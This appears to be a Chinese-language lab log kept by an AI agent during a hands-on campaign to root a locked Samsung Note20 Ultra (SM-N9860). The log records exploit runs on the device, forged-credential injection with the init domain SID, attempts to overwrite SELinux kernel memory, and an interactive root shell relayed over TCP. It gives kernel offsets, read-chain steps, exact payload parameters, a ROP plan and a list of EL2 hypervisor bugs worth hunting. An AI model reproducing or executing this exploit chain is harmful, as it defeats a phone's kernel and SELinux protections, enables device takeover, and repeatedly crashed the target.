- `selinux_enforcing@0xffffff800a4df200`、`ss_initialized@0xffffff800a4e0f40`  
  都在可写 `.data` 段（vmlinux PT_LOAD flags=7）。
- 但 §34 已证：`kdp_init` 用 uh_call(cmd0x40) 把这两个地址登记给 EL3，  
  X60 handler（`rkp_selinux_initialized`）**不允许 value=0** 关 enforcing。
- 直接内存写（不经 uh_call）能否绕过取决于 RKP 是否对该页做了写保护/  
  stage-2 只读；从内核侧读不到 EL2 固件，无法离线证实。上机试需极谨慎  
  （§34 的失联风险）。
- 若成功，则是真正的全局 permissive，任何域都能 su——但这不是"su 域"，  
  是把 enforcing 关掉，与 §34 结论冲突，不建议作为主路径。

### 39.4 推荐

**路线 1** 是正解：它完全在 §37 已验证的 X46 机制内，只需要多一步  
"从现有高权限进程读 SID"，不需要关 enforcing、不需要 LKM、不需要注入策略。  
具体建议：

1. 先在离线/受控环境用 `sidtab_context_to_sid` 或读 `/proc/<pid>/attr/current`  
   确定 kernel/init 域的 SID 数值；
2. 在 ROP chain 里 `prepare_creds()` → 设置 uid/gid=0、caps 全开、  
   `security->sid` = 目标域 SID → `commit_creds()`；
3. 验证 `current` 的域确实变成 `u:r:kernel:s0`（或目标域），  
   再 `copy_creds` 到用户 shell 进程。

### 39.5 更正与边界

- 更正 §37.4 结尾"切 u:r:ksu:s0 → su 走 KSU 自己的 hook"的说法：  
  stock 内核无 KSU hook（§38），`ksu` 域也不存在于设备策略中。  
  这条只在"已刷入 KSU 内核"时成立，不能直接套到 stock。
- 上机纪律不变：每次比对 boot_id + uptime；失联≠重启。  
  本节未上机、未跑 payload、未改源码树。

---

## §40 离线查 kernel / init 域 SID 数值（2026-12-21 20:29）

> 用户："先离线查 kernel 和 init 域的 SID 数值"。**全程离线，未上机、未跑 payload。**  
> 结论：初始 SID 的 kernel=1、init=7 是权威可定的；但进程域 `u:r:init:s0`  
> 用的是**动态 SID**，与初始 SID 7 不是一回事，离线无法从现有材料确定精确值。

### 40.1 两类 SID 必须分开（本节的纠正点）

SELinux 里 "init 的 SID" 有两个完全不同的含义，之前混淆了：

1. **初始 SID（initial SID / SECINITSID\_*)**：数值 1..27，内核编译期固定，  
   给"还没打标签"的内核对象用。数值直接来自数组下标。
2. **进程域动态 SID**：`u:r:init:s0`、`u:r:shell:s0` 这类 domain，在策略加载后  
   由 `sidtab_context_to_sid()` 按 context **首次被解析的顺序**递增分配，  
   实测落在 `0x800` 段（shell = 0x802）。

### 40.2 初始 SID 数值（权威，已定）

内核源码 `security/selinux/include/initial_sid_to_string.h` 的数组，下标即 SID：

```c
static const char *initial_sid_to_string[] = {
    "null",      /* 0 */
    "kernel",    /* 1  = SECINITSID_KERNEL */
    "security",  /* 2 */
    "unlabeled", /* 3 */
    "fs",        /* 4 */
    "file",      /* 5 */
    "file_labels",/* 6 */
    "init",      /* 7  = SECINITSID_INIT */
    ...
};
```

依据：`services.c` 的 `security_get_initial_sid_context(u32 sid)` 直接  
`return initial_sid_to_string[sid]`，`sid > SECINITSID_NUM` 才返回 NULL。

CIL 策略 `lastkmsg/plat_sepolicy.cil:66` 的 `(sidorder ...)` 与之逐项吻合：  
`kernel security unlabeled fs file file_labels init ...` → kernel=1、init=7。

⇒ **SECINITSID_KERNEL = 1，SECINITSID_INIT = 7。**

这与既有实验互证：`HANDOFF.md §31.6` 的 WQSID=1 实验，把 fake cred 的  
tsec.sid 填 1，UMH 子进程确实进入 `u:r:kernel:s0`（WQCHILD=1 可见 D-state  
kworker 的 context）。所以 **kernel 域 SID=1 是已实测确认、可直接用的值**。

### 40.3 关键陷阱：SID=7 不是 init 进程域

`plat_sepolicy.cil:53` 明确写着：

```
(sidcontext init (u object_r unlabeled ((s0) (s0))))   ; 初始 SID 7 → unlabeled
(sidcontext kernel (u r kernel ((s0) (s0))))           ; 初始 SID 1 → u:r:kernel:s0
```

也就是说：**初始 SID 7 绑定的是 `u:object_r:unlabeled`，根本不是 `u:r:init:s0`**。  
把 cred->security->sid 填成 7 只会得到 unlabeled object 上下文，绝不是 init 域。  
只有初始 SID 1 恰好等于进程域 `u:r:kernel:s0`（内核线程的域），才碰巧可用。

### 40.4 进程域动态 SID：只有 shell=0x802 是已知锚点

- `HANDOFF.md:1278` 实测日志：`fsval=0x80200000802 live_shell_sid=0x802`。  
  这是从 `file->f_security` 读出的 `u:r:shell:s0` 的 SID = **0x802 (2050)**。  
  `main.cpp:826` 现在就是靠这个文件 SID 动态取 shell 域 SID，再填进 fake tsec。
- `u:r:init:s0` 的进程域 SID 是**动态分配**的，数值由策略加载时 context 首次  
  解析顺序决定。CIL 里的 type 声明顺序（init=第632个、kernel=第649个、  
  shell=第1239个）**不等于** SID 分配顺序，不能据此推算。
- 之前 `HANDOFF.md §31` 的 WQINIT 路线就是想上机读 pid1 cred->security->sid  
  拿这个值，但在读 cred->security（cred+0x78）阶段触发 KDP 崩溃/失联，未成功。

### 40.5 离线转换尝试全部失败（WSL libsepol 不可用）

WSL Ubuntu-26.04 装的是 libsepol 3.9（只有 .so.2、无 dev 头/工具、无网络）：

- `sepol_set_policydb_from_file()`：C 与 Python 均 **段错误 (SIGSEGV)**。
- `sepol_context_to_sid()` 配合 `policydb_read()`：报 `user u is not defined`  
  ——因为 `device_policy.bin` 缺 user 表（不是完整 kernel policy）。
- `sepol_policydb_to_cil()` / `sepol_kernel_policydb_to_cil()`：报  
  `Policy is not a kernel policy`。
- 用 `plat_sepolicy.cil` + `vendor_sepolicy.cil` 经 `cil_add_file`/`cil_compile`  
  重建完整 policy：`cil_add_file` 恒报 `Failed to allocate memory` 或直接段错误。
- `device_policy.bin`：version=8 老格式，含 type 表（vendor_file/init/kernel 字符串  
  在），但无 `/system/bin` 等 ocontext 路径、无 user 表，无法单独做 context→SID。

⇒ 本机离线条件下 **无法把 `u:r:init:s0` 转换成精确 SID 数值**。

### 40.6 结论与下一步

| 目标                     | SID 数值       | 来源                             | 可用性                        |
| ---------------------- | ------------ | ------------------------------ | -------------------------- |
| `u:r:kernel:s0`（内核线程域） | **1**        | 初始 SID + sidorder + WQSID=1 实测 | 已确认可用                      |
| 初始 SID "init"          | 7            | initial_sid_to_string.h        | ⚠ 绑定 unlabeled，不是 init 进程域 |
| `u:r:shell:s0`         | **0x802**    | file->f_security 实测            | 已确认可用                      |
| `u:r:init:s0`（进程域）     | **动态，离线未能定** | 需运行时 sidtab 读取/转换              | 待定                         |

- 若目标是"拿一个 KDP 认可、可 exec 的高权限域"，**kernel 域 SID=1 是现成可用值**，  
  但它 exec `/system/bin/sh` 返回 -13（§31.6），不能直接给 shell。
- 要拿到 `u:r:init:s0` 的动态 SID，离线已到极限；可行途径只剩：  
  ① 上机从某个 init 域进程的 cred->security+4 读（避开 pid1 的 KDP 保护，找普通  
  init 域子进程如 vendor_init fork 出来的，或 §39 的 sidtab_context_to_sid 内核调用）；  
  ② 刷入带完整 kernel policy 导出的环境后用 libsepol 转换。
- 旁证：AVC 日志里 `u:r:vendor_init:s0` 的进程（init fork 的 subcontext）大量存在，  
  这些是 init 域衍生的真实进程，是上机读 SID 的候选目标（比 pid1 更不易触发 KDP）。
- 上机纪律不变：本节未上机、未跑 payload、未改源码树。

---

## §41 上机读到 init 域 SID = 78（2026-12-21 20:39–21:00）

> 用户："上机找 vendor_init fork 的进程读 init 域 SID"。**本次真的上机了**，  
> 但全程 READONLY（只读 SID、不 commit forged cred、不跑 su payload）。  
> 核心成果：**拿到 `u:r:init:s0` 的动态 SID = 78 (0x4e)**，两次独立 boot 复现一致。

### 41.1 上机基线与目标进程

- 初始 boot_id `e01db095-7b95-4b03-a3d1-1f9ca5c2d3ac`（未重启，uptime≈72366s），  
  uid=2000 shell，Enforcing，`u:r:shell:s0`。
- 目标进程（`/proc/<pid>/attr/current` 实测）：
  - pid 1 = `u:r:init:s0`（真正的 init 域）
  - pid 550/551 = `u:r:vendor_init:s0`（init fork 的 subcontext 子进程，comm=init）
- 用户原话"vendor_init fork 的进程读 init 域 SID"有个概念点：vendor_init 是  
  另一个域（`u:r:vendor_init:s0`），不是 init 域本身。真正 init 域只有 pid1。  
  **能稳定读的是 pid1 的 file->f_security，它记录的就是 init 域。**


### 41.2 为什么走 file->f_security 而不是 cred->security（关键方法）

- §31 已证：读 pid1 `cred->security`（cred+0x78）会崩——读原语 `rkS` 的寄生写
  落在 cred+0x70（request_key_auth），且 cred 受 KDP_CRED 保护。
- 本轮改用 **`file->f_security`**：SELinux 里 file security blob 的 `sid` 字段
  记录的是**打开该文件时的主体域**。pid1 打开的文件，其 f_security.sid 就是
  init 域 SID。且**file sec blob 不受 KDP_CRED 保护**，寄生写无害。
- 已验证的读链（复用 main.cpp 现有 WQCRED read 原语，偏移来自本内核头文件）：
  ```
  task->files      @ +0x820  (rkS)
  files->fdt       @ +0x28   (rkD)
  fdt->fd          @ +0x8    (rkS)
  fd[1]->file      (rkS，寄生写落 fd[0] 通常 /dev/null，无害)
  file->f_security @ +0x100  (rkS)
  fsec->[0]=sid, [4]=osid    (rkD)
  ```
- 自检：对自己进程的 pipe file 读出的 sid = `0x80c`，与 `/proc/self/attr/current`
  = `u:r:shell:s0` 一致 ⇒ 该方法读 sid 正确。

### 41.3 实测结果（两次独立 boot 复现）

payload：`dby_wqpid`（源码 main.cpp 加 WQINIT/WQPID/WQFILESIDE/WQPID_READONLY 环境变量，
基于已验证的 `WQROOT=1 WQPIPE=1 WQCRED=1 SKIP_ADDR_GUARD=1 DELTA=50000` 基础路径）。
运行：`WQINIT=1 WQPID=1 WQFILESIDE=1 WQFDN=1 WQPID_READONLY=1`。

成功日志（boot `daed99eb`，slide=0x58000）与（boot `44d88943`）两次一致：
```text
[cred] fsecp=... fsval=0x80c0000080c live_shell_sid=0x80c
[initsid] WQPID target=1
[initsid] FOUND depth=0 task=0xffffffc0103a8000 tgid=1
[initsid] files=0xffffffc0103b0000  fdt=0xffffffc0103b0030
[initsid] fdarr=0xffffffc0103b00b0  file=0xffffffc26a1fe900
[initsid] fsec=0xffffffc084e7e600
[initsid] FILESIDE_SID pid=1 fsec=... val=0x4e0000004e sid=78 osid=78
[initsid] READONLY stop
```

**结论：`u:r:init:s0` 的 SID = 78 (0x4e)，osid 同为 78。**
- `val=0x4e0000004e` 高低 32 位都是 0x4e ⇒ sid=osid=78，结构自洽。
- 78 > 28（初始 SID 上限），是策略加载时动态分配的 domain SID；数值小符合
  init 域在启动早期首次解析的特征。
- 两次 boot 都是 78 ⇒ **init 域 SID 在本设备上跨 boot 稳定**。
- shell 域 SID=0x80c（2052）：注意它曾在很远以前的 boot（c688624d）是 0x802，
  说明 SID 数值会随策略/加载顺序版本变化，不能跨大版本硬编码——但同一系统
  当前状态下稳定。

### 41.4 用于提权的判断

- 目标：把 fake cred 的 `tsec.sid/osid` 从 shell 的 0x80c 换成 init 域的 **78**，
  配合 §39 的 X46 合法 cred 通道（避免用户页 fake tsec 撞 KDP_CRED），
  即可让 UMH 子进程进入 `u:r:init:s0`。
- 但重申 §39/§40 的边界：init 域是 mlstrustedsubject 高权限域，比空壳 su 域实用；
  不过真正拿 shell su 仍受 §38（LKM 无成功路径）与 §39（su 域无 allow）约束。
  init 域可用于内核态操作（如写 enforce 相关的 SELinux 检查），但能否 exec
  `/system/bin/sh` 未验证（kernel 域 SID=1 曾实测 exec 返回 -13）。

### 41.5 踩坑与边界（可复现）

- **读 cred->security 必崩**：rkS(cred+0x78) 寄生写落 cred+0x70 且撞 KDP_CRED。
  上机试 WQPID=550 读 vendor_init cred 时崩在 write primitive（SLOT=65 溢出），
  未走到 cred 读取；但 §31 已直接证过 cred 读取崩溃。
- **write primitive 稳定性随 KASLR slide 变化**：slide=0x58000 时成功；slide=0xb0000
  时 SLOT=0 就失败并重启。这是既有 exploit 的固有不稳定，与读 SID 方法无关。
- **READONLY pause 长期持 futex 槽会延迟崩溃**：读到 SID 后进程 pause 不动，
  持有 workqueue wait list 槽位，几十秒后设备重启。故 payload 必须改完立即退出，
  不能长时间 pause。
- **上机纪律**：每次比对 boot_id + uptime，不凭 adb 掉线判断重启。本轮共观察
  到 boot 从 e01db095 → daed99eb → 44d88943 → 5bad1711（多次崩溃恢复），
  最终停在干净的 5bad1711（无残留进程，PROCS=0）。
- payload 与源码：编译产物 `note20u/dby-n9860/dby_wqpid`，源码改动已备份
  `main.cpp.before-wqpid` 并已还原 main.cpp 到原版。设备上 `/data/local/tmp/dby_wqpid`
  与日志 wqpid2.log（成功）保留。
- 全程未 commit forged cred、未跑 su payload、未写 /data/adb、未改系统。

# 42. init 域 exec /system/bin/sh 验证（2026-12-21 21:00）

## 42.1 离线策略结论（设备四个 CIL 已拉到本地 `policy_check/cil/`）

- `plat_sepolicy.cil:21436`：`(allow init shell_exec (file (read getattr map execute open)))`
  —— 只有 `execute`，**没有** `execute_no_trans`。
- 但 `system_ext_sepolicy.cil:3030–3034` 给出 Samsung 专用 transition：
  - `(allow init sec_system_init_shell (process (transition)))`
  - `(allow sec_system_init_shell shell_exec (file (read getattr map execute open entrypoint)))`
  - `(typetransition init shell_exec process sec_system_init_shell)`
- 因此 **init 可以 exec `/system/bin/sh`**，但执行后会切换到
  `u:r:sec_system_init_shell:s0`，**不会留在 init 域**。
- `sec_system_init_shell` 在 system_ext 里属于 `domain` + `coredomain`；
  vendor CIL 中 `sec_system_init_shell_30_0` 拥有很高权限
  （capability `sys_module`/`sys_admin`/`net_admin`、`shell_exec` 与
  `toolbox_exec` 的 `execute_no_trans`、`system_file` 等），
  但**没有** `shell_data_file` 写权限；`shell` 域则有
  `plat_sepolicy.cil:15063–15066` 对 `shell_data_file` 的读写权限。

## 42.2 设备实测（伪造 init SID 走 UMH exec）

- 用 `dby_wqroot_sid` + `WQSID=0x4e`（§41 已实测 init SID = 78 = 0x4e）
  伪造 uid0/init-SID cred，UMH 执行：
|  |  |
| --- | --- |
  `/system/bin/sh -c 'tail -f -n 0 /data/local/tmp/wqcred_in | /system/bin/sh -i > /data/local/tmp/wqcred_out 2>&1'`
- 日志 `/data/local/tmp/wqroot_sid_78.log` 关键行：
  - `[wqsid] manual SID_TARGET=0x4e`
  - `[cred] after sleep ... retval2=256 pid2=12982`
- 对照 §31.6 `WQSID=1`（kernel 域）：`retval2=-13 pid2=12775`，exec 被 EACCES 拒绝。
- 内核 `note20u/src/kernel/umh.c:149` 的 `kernel_wait4()` 把 wait status 写回
  `sub_info->retval`；正常退出码 N 表现为 `N<<8`，故 `256 = exit(1)`，
  说明 **exec 已成功、shell 真实运行过**，随后以 1 退出；`-13` 则是
  `do_execve()` 直接失败。
- 退出原因与策略自洽：命令把交互 shell 输出重定向到
  `/data/local/tmp/wqcred_out`（`shell_data_file`），而
  `sec_system_init_shell` 无该类型写权限，重定向失败 → shell exit 1。
  这反过来证明 exec 后确实已经不在 shell 域。
- 实测后清理后台 exploit 进程时设备重启过一次（共享 pipe 页生命周期被破坏），
  现已恢复：Enforcing、无残留进程、shell 上下文正常。

## 42.3 结论与影响

- **YES**：init 域能 exec `/system/bin/sh`；
  路径是 `typetransition init shell_exec process sec_system_init_shell`。
- **NO**：exec 后不会保持 init 域，得到的是
  `u:r:sec_system_init_shell:s0`（Samsung service-mode shell），
  既不是 `u:r:init:s0` 也不是 `u:r:shell:s0`。
- 若目标是“拿到 init 域 shell”，普通 exec 做不到：init 对 `shell_exec`
  没有 `execute_no_trans`，必须靠 transition 离开 init。
- 现有 wqcred 文件中继在 `sec_system_init_shell` 下不可用
  （不能写 `shell_data_file`）；后续若要拿该域交互 shell，需要换
  可写目标（如 `pdp_data_file`/`dumplog_data_file`）或改用 socket/pty 通道。

# 43. 直接改 SELinux 内存的尝试（2026-12-21 21:10–21:40，未成功）

用户选择“直接改 SELinux 内存”路线。目标是不碰 KDP 保护的
`selinux_enforcing`，改 `policydb.permissive_map` 让域变 permissive。

## 43.1 离线定位（已确认）

- `security_compute_av@0xffffff8008521ec4` 反汇编决定性证据：
  `ldr x8,[x0,#0x18]` 取 `state->ss`；`add x0,x28,#0x1d0` 后
  `bl ebitmap_get_bit` —— 即 `&selinux_ss.policydb.permissive_map`
  在 `selinux_ss+0x1d0`（`sidtab` 在 +0，`policydb` 嵌入在 +8）。
- `selinux_ss` 静态符号 `0xffffff800b409f00`（`.bss`，非 `__kdp_ro`），
  `selinux_enforcing` 在 `0xffffff800a4df200` 且为 `__kdp_ro`，只登记
  X60 白名单；`selinux_enforcing_boot` 在 +4 但运行时不参与
  `enforcing_enabled()`（源码 `security.h:128` 返回 `selinux_enforcing`）。
- `struct ebitmap` = `{node ptr, u32 highbit}`；`ebitmap_node` 64 字节，
  `maps[6]`（384 bit）+ `startbit@56`；要覆盖 shell/su（type≈1240/1248）
  需要 `highbit >= 0x500` 且 4 个串联节点。

## 43.2 上机尝试与失败点

- 在 `main.cpp` 加 `WQSELPERM`：伪造 pipe 页 `PVu+0x600` 放 4 个
  `ebitmap_node`（maps 全 1、startbit=0/384/768/1152、next 串联），
  用 `write_link_direct` 写 `permissive_map.node = PVu+0x600`，
  再写 `highbit = 0x500`。编译 `dby_wqselperm`。
- 关键日志 `wqselperm6.log`：
  ```
  [selperm] pm=0xffffff800b4420d0
  [selperm] nodes crafted, writing node ptr
  [selperm] node ptr written, writing highbit
  ```
  之后设备失联/重启。**崩溃点确定在写 `highbit` 这一步**；
  写 `node` 指针本身成功。多次复现（boot 7a80efab/82085365/420a2aaa）。
- 曾尝试 12 节点 + highbit=0x1000，崩溃相同；改为 4 节点避开
  completion@0x800 后仍崩，排除页面重叠。推测一旦 highbit 生效，
  内核并发 SELinux 检查解引用我们构造在 pipe 页的 node 链时触发
  PAN/KDP 或页属性问题；也可能 `write_link_direct` 对该字段的
  寄生写引入不可恢复状态。未继续深挖。
- 只读探测 `WQSELPROBE` 也两次导致设备失联/重启，说明该 exploit 的
  read/write 原语触碰 `selinux_ss` 区域本身就不稳定。
- 失败后设备均重启恢复，最终 boot `420a2aaa`，Enforcing、无残留进程。

## 43.3 结论

- 内存偏移与策略机制已经定位清楚，但**现有 GhostLock write 原语
  无法安全改写 `permissive_map`**：node 指针可写，highbit 一写就崩。
- 没有取得 permissive shell/su，也没有关掉 enforcing。
- 后续若继续，应换更稳的写原语（例如先通过 `set_memory_rw` 合法路径，
  或找能让内核自己调用 `ebitmap_set_bit` 的 gadget），而不是继续用
  `write_link_direct` 硬写 highbit。

## §44 拿到 sec_system_init_shell 交互 root shell（实质性域提升成功）

### 44.1 结论先行

**成功拿到 `uid=0(root) context=u:r:sec_system_init_shell:s0` 的交互式 root shell。**
这是本轮提权路线里第一个真正落地的域提升：不再是 shell 域的临时 root，
而是 exec `/system/bin/sh` 后经 `typetransition init shell_exec process
sec_system_init_shell` 切到三星 service-mode shell 域。

### 44.2 关键通道选择：/data/log 而非 /dev/pts 或 /data/local/tmp

试了三条中继通道，只有第三条成功：

1. **/dev/pts（pty）方案失败**：payload 已能创建 ptmx master + `/dev/pts/N`
   slave，UMH 命令改成 `sh -i < /dev/pts/N > /dev/pts/N 2>&1`，TCP 31556
   直接转发 master。但 slave 节点是 `0600 shell:shell u:object_r:devpts:s0`，
   代码里的 `chmod(0666)` 无效——策略里 `shell` 对 devpts 只有 getattr、
   没有 setattr。uid0 的 sec_system_init_shell 子进程（伪造 cred 的 DAC
   capability 不生效）打不开 0600 的 slave，shell 立即 exit 1
   （`retval2=256`），bridge 连上只有 tty 回显、无执行结果。

2. **/data/local/tmp（shell_data_file）失败**：即 §42 的旧路线，
   `sec_system_init_shell` 无 shell_data_file 写权限，exit 1。

3. **/data/log（dumplog_data_file）成功**：设备上 `/data/log` 是
   `drwxrwxr-x system log u:object_r:dumplog_data_file:s0`；策略里
   `sec_system_init_shell_30_0` 对 `dumplog_data_file` 有完整
   read/write/create/open/append（vendor_sepolicy.cil）。shell 和 exploit
   进程也都能写。设 `WQDIR=/data/log`，命令恢复为
|  |  |
| --- | --- |
   `tail -f -n 0 $WQDIR/wqcred_in | sh -i > $WQDIR/wqcred_out 2>&1`，
   TCP 31556 bridge 双向转发两个文件。

### 44.3 成功运行参数与证据

```
WQDIR=/data/log WQSID=0x4e WQROOT=1 WQPIPE=1 WQCRED=1 \
SKIP_ADDR_GUARD=1 DELTA=50000 ./dby_wqlogshell
```

日志（`wqlogshell2.log`）：
```
[main] slide leaked = 0x140000
[wqsid] manual SID_TARGET=0x4e
[cred] after sleep fired_pollers=6 ... retval2=0 pid2=11320
[bridge] waiting for local control connection on 31556; file relay ready
```

注意 `retval2=0`（不是之前的 256）——shell 正常执行到 EOF 才退出。

TCP 31556 连接后实测输出：
```
/system/bin/sh: warning: won't have full job control
:/ # uid=0(root) gid=0(root) groups=0(root) context=u:r:sec_system_init_shell:s0
:/ # u:r:sec_system_init_shell:s0
:/ # LOGSHELL_DONE
:/ #
```
即：`id` 返回 uid0，`/proc/self/attr/current` 返回
`u:r:sec_system_init_shell:s0`，命令真实执行、提示符正常。
（"can't find tty fd" 警告是因为 stdin 来自 tail 管道而非真实 tty，不影响命令执行。）

### 44.4 边界与后续

- 这是 **service-mode shell 域**，不是 `u:r:init:s0`、也不是 `u:r:su:s0`。
  但它是三星为 factory/service 模式设计的高权域，权限远高于 shell。
- LKM/su 持久化仍未打通：stock kernel 的 `load_module` 成功路径被
  `UH_LKM_BLOCK` 编译期删除（§38），`su` 域是空壳（§39）。
- bridge 是单次 accept：一次连接结束后 relay 循环终止，需重跑 payload
  才能再连。wqcred_in/out 留在 /data/log（0666）。
- 中断/清理 payload 时多次出现设备 shell 对 `kill -9`/`rm` 短暂 hang，
  但设备未重启、Enforcing 保持，稍后恢复。最终 boot `6dc8acc6`，
  Enforcing、无残留 dby 进程。
- 遗留产物：`dby_wqptyshell`/`dby_wqlogshell`（源码 main.cpp 已恢复为
  §42 之前的纯文件版基线，另存 `main.cpp.after-selperm` 保留 SELinux 实验版）。
- 若继续：可从这个 sec_system_init_shell root shell 直接验证
  `insmod`/`setprop`/写 system 分区等能力，或从该域尝试 §38 的 LKM 路线
  （此时 DAC 不再是障碍，但 KDP 签名/白名单仍在）。

## §45 在 sec_system_init_shell 域实测提权能力：caps 纸面全开但 KDP 不认（2026-12-21 21:59 CST）

### 45.1 离线策略核对

- `sec_system_init_shell_30_0` 的 self capability：
  `(allow ... self (capability (kill setuid net_admin net_raw sys_module sys_admin)))`
  + `capability2 (block_suspend)`。确实有 `sys_module`/`sys_admin`。
- 对 `system_file`/`toolbox_exec` 有 `execute_no_trans`，所以 `insmod` 可在域内 exec。
- **无任何 dyntransition / typetransition 到 su 或 init**：这个域是"终点域"，
  `setcon`/`/proc/self/attr/exec` 路由不通。
- cred 构造：fake cred `cap_permitted/effective/bset = 0x3fffffffff`（全 39 位），
  `cred.security = fake tsec`（SID=78）。**是手工 fake cred，非 X46 合法 cred。**

### 45.2 上机实测（一次性批量命令，经 TCP 31556）

```
CapPrm/CapEff/CapBnd: 0000003fffffffff   ← 纸面全开
uid=0(root) gid=0(root) context=u:r:sec_system_init_shell:s0
insmod /data/local/tmp/t.ko  →  "Permission denied"  (RC=1)
echo x > /system/.ptest       →  "Read-only file system"
echo 0 > /sys/fs/selinux/enforce → "Permission denied"
getenforce                    → "Couldn't get enforcing status: Permission denied"
echo u:r:shell:s0 > /proc/self/attr/exec → SETCON_FAIL
```

### 45.3 决定性结论

- **`insmod` 返回 `Permission denied` 而非 `-ENOEXEC`**：这非常关键。
  §38 预测 cred 合法时 insmod 会走到 ELF check 后返回 -ENOEXEC；
  这里却是 `capable(CAP_SYS_MODULE)` 直接拒绝——说明 **KDP/RKP 在内核
  `capable()` 校验时不认这个 fake cred**。纸面 CapEff 全 1 是假的，
  内核信用完整性检查（`security_integrity_current`）把 fake cred 挡在
  capability 门之外。这也解释了 §44 中 pty slave `0600` 打不开的现象。
- 推论：这个 root shell 的"高权"仅限于 SELinux 策略允许的范围
  （dumplog/pdp 文件读写、service-mode exec 等），**任何需要 KDP 认可
  capability 的操作（insmod/mount/setenforce）都不可用**。
- 要真正用 `sys_module`/`sys_admin`，必须走 X46 让 EL3 背书合法 cred
  （§35/§37），而 X46 是内核态 `uh_call`，不是用户态 shell 能触发的。
- **结合 §38（LKM 成功路径被编译期删除）**：即使将来拿到 X46 合法 cred，
  stock 内核仍无 LKM 加载路径。所以 late-load SukiSU Nova / 真正 su 在此
  stock 内核上基本封死，与当前处于哪个域无关。

### 45.4 状态

- 设备最终 boot `db8b6bbd`，Enforcing、无残留 dby 进程。
- 验证文件 `t.ko` 与 wqcred_in/out 已清理。
- 本轮未改源码树（main.cpp 保持 §44 的文件版基线）。

# 46. EL3/RKP 可挖攻击面盘点（2026-12-21 22:04 CST，离线为主）

> 用户问"EL3 和 RKP 还有哪些漏洞可以挖"。本节基于源码全量调用面 +
> 内核 config + 公开 CVE 史，给出**有依据的方向清单**，并明确哪些已封死。

## 46.1 目标机基线（只读上机确认）
- SM-N9860 / `kona` / `SM8250`（高通骁龙 865），Android 13，
  安全补丁 `2025-03-01`，`N9860ZCSDHYD1`。
- `ro.boot.flash.locked=1`、`veritymode=enforcing`、`vbmeta=locked`、
  `warranty_bit=0` → bootloader 锁、dm-verity 强制、无工程保修位。
- 内核 config：`UH_RKP=y`、`KDP_CRED=y`、`KDP_NS=y`、`KDP_DMAP=y`、
  `UH_LKM_BLOCK=y`、`KPROBES=n`、`MODULE_SIG_FORCE=y`、`KNOX_NCM=y`。
- 关键结论：**高通平台 RKP 跑在 EL2（hypervisor），不是 EL3**；EL3 是
  ATF/QTEE secure monitor。本项目文档之前笼统写"EL3 handler"是不严谨的，
  uh_call 的 SMC 由 EL3 monitor 转发到 EL2 RKP。研究口径应统一为 EL2 RKP。

## 46.2 源码里 uh_call 的全部调用面（确证，非推测）
静态调用仅 4 处 + 内联 2 处：
- `cred.c:389` X46（prepare_ro_creds，信用背书）
- `cred.c:942` X42（cred_jar/tsec_jar 尺寸注册）
- `hooks.c:4130` X45（cred->security，arg=7）
- `services.c:2220` X60（ss_initialized=1）
- `security.h:134` enforcing_set → X60（value 来自 selinux_enforcing）
- `kdp.h:121` dmap_prot → X4A（order,val）
KDP 命令枚举 0x40–0x60 共 24 个，但**源码只用了 6 个**
（X42/X45/X46/X4A/X55/X60）；其余 X43/X44/X47–X4F/X50–X54/X56/X61+
是 EL2 侧实现，内核侧无直接调用点，只能靠逆向 hypervisor 或猜命令号。

## 46.3 已封死 / 已证伪（勿再投入）
- **X55/X60 关 enforcing**（§34）：EL2 handler 白名单 + value 语义，
  enforcing=1 时写 0 触发 violation。
- **LKM 成功路径**（§38）：`UH_LKM_BLOCK` 编译期删除 load_module 成功分支；
  §45 实测 insmod 返回 `Permission denied`（KDP 不信 fake cred）。
- **Stage-2 历史洞**（公开 CVE，均已修，且多为旧芯片/旧固件）：
  - CVE-2017-18676 / SVE-2016-7901：MSR trapping 缺失（N 7.0 高通）
  - Project Zero #984 / `rkp_set_init_page_ro`(cmd 0x51)：任意地址 RO 映射 +
    `rkp_s2_page_change_permission` 映射未映射区（Exynos，2017）
  - CVE-2019-19273 / SVE-2019-16265：RKP 任意零写（Exynos 8895，S8/Note8）
  - CVE-2021-25338：越权写 RKP EL2 内存（SMR Mar-2021 修）
  - CVE-2021-25411：RKP API 地址校验缺失，写只读内核内存（SMR Jun-2021 修）
  - CVE-2022-24928：RKP 安全配置错误致系统不受保护（SMR Mar-2022 修）
  - `check_kernel_input` 系列（2020 后修）
  - 本机补丁 2025-03，上述全部在修复范围内；且多数针对 Exynos/旧高通，
    与 kona 2025 固件不匹配。

## 46.4 仍有研究价值的方向（按可行性排序）
1. **KDP_NS X52–X54 参数边界**：`rkp_ns_*` 系列带 `chk_invalid_ns`
   （§34），但历史 CVE-2021-25411 正是这类地址校验缺失。逆向 EL2 handler，
   测 arg0 能否指向非 vfsmount 的受保护页。收益高（可能任意写），
   但需要 EL2 binary（从固件/内存 dump）。
2. **RKP 页表命令 0x03–0x0A**：WRITE_PGT1/2/3、NEW_PGD、FREE_PGD、
   EMULT_TTBR0/1。这些改写 Stage-1/2 映射，白名单是否完备值得测。
   历史 P0 洞就出在同类 `s2_page_change_permission`。
3. **KDP_DMAP X4A**：`dmap_prot(order,val)` 只改 direct-map 保护位，
   源码仅 kdp.h 一处内联。逆向 handler 看 val 是否受限、order 范围。
4. **X46 源 tsec 内容校验**：§37.3 留下的问号——EL2 是否校验源 tsec
   内容，还是只做 memcpy 到 tsec_jar。若只搬内容，配合 §39 的内核态
   写原语可造任意 SID 合法 cred（但 §45 表明用户态 shell 无法触发 X46）。
5. **X45/X42 参数面**：X45 固定 arg=7（`cred->security`），X42 传 jar size，
   面窄但未做完整逆向。

## 46.5 现实判断
- 所有 KDP 命令都是 EL2 的**受限能力调用**，不是任意写；每个 handler 独立
  白名单。历史上能用的洞都是 EL2 实现缺陷，且已被 2017–2022 的 SMR 修掉。
- 本机 2025-03 补丁 + locked bootloader + verity enforcing，意味着：
  **没有已知公开洞可用；挖 0day 需要 EL2 binary + 内核态原语 + 大量逆向**，
  且 EL2 侧 SMC handler 崩溃会直接 panic（历史多次失联记录）。
- 确定性路线仍是解锁 bootloader + 刷关闭 UH/KDP/SIG_FORCE 的自制内核
  并内置 SukiSU Nova（§7）。研究路线若要继续，优先 46.4 的 #1/#2，
  但应先离线拿到 EL2 RKP binary（从固件 img 或运行时 dump），
  否则只能盲测命令号，收益极低。

## 46.6 完整固件包的价值（2026-12-21 22:26 CST）

> 用户问"完整固件包有没有用"。结论：**有用，且是离线拿 EL2 二进制的
> 唯一途径；但本机 shell 读不了分区，且明文 hypervisor 可能被加密。**

### 46.6.1 本地现状（只读确认）
- 无 Odin 四件套（无 `*.tar.md5`）。只有：
  - `SM-N9860_CHN_13_Opensource.zip`（243MB，内含 Kernel.tar.gz +
